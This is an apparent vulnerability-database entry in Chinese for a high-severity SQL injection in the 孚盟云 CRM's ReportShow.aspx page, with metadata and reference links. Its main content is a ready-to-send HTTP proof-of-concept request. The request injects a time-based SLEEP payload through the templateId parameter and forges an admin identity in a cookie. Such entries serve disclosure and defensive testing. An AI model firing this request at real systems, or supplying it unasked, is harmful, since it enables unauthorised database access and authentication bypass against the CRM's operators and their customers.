---
title: 孚盟云 ReportShow.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云
published: '2025-10-13'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1977628496477949952
biupoc_url: https://poc.biu.life/ti/VuK4JKgHceZhAQfrc8F-sz3S4AdcWi9iiKa87HAKcVTSDhIiMVURx7tWgMLUrHk_D7eheYO_pD_MSPuDid9UZkafxRc
references:
- https://mrxn.net/jswz/fumacrm-ReportShow-sqli.html
- https://cn-sec.com/archives/4556724.html
- https://www.ddpoc.com/DVB-2025-9327.html
- https://cn-sec.com/archives/tag/%E5%AD%9F%E7%9B%9F%E4%BA%91
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AD%9F%E7%9B%9F%E4%BA%91/%E5%AD%9F%E7%9B%9F%E4%BA%91%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3MailAjax.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# 孚盟云 ReportShow.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VuK4JKgHceZhAQfrc8F-sz3S4AdcWi9iiKa87HAKcVTSDhIiMVURx7tWgMLUrHk_D7eheYO_pD_MSPuDid9UZkafxRc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云
- **收录日期**：2025-10-13
- **PoC 状态**：Public

## 描述

孚盟云 ReportShow.aspx SQL注入漏洞

## PoC

```http
GET /m/Dingding/ActiveReport/ReportShow.aspx?templateId=1'%3BSELECT%2BSLEEP(8)%23 HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Cookie: UserCookie={"empId":"admin","corpId": "1","loginUser":"admin"}
User-Agent: Mozilla/5.0 (Fedora; Linux i686) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2025/2025_孚盟云-reportshow-aspx-sql注入漏洞.http`](../../pocs/2025/2025_孚盟云-reportshow-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1977628496477949952
- https://mrxn.net/jswz/fumacrm-ReportShow-sqli.html
- https://cn-sec.com/archives/4556724.html
- https://www.ddpoc.com/DVB-2025-9327.html
- https://cn-sec.com/archives/tag/%E5%AD%9F%E7%9B%9F%E4%BA%91
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AD%9F%E7%9B%9F%E4%BA%91/%E5%AD%9F%E7%9B%9F%E4%BA%91%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3MailAjax.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
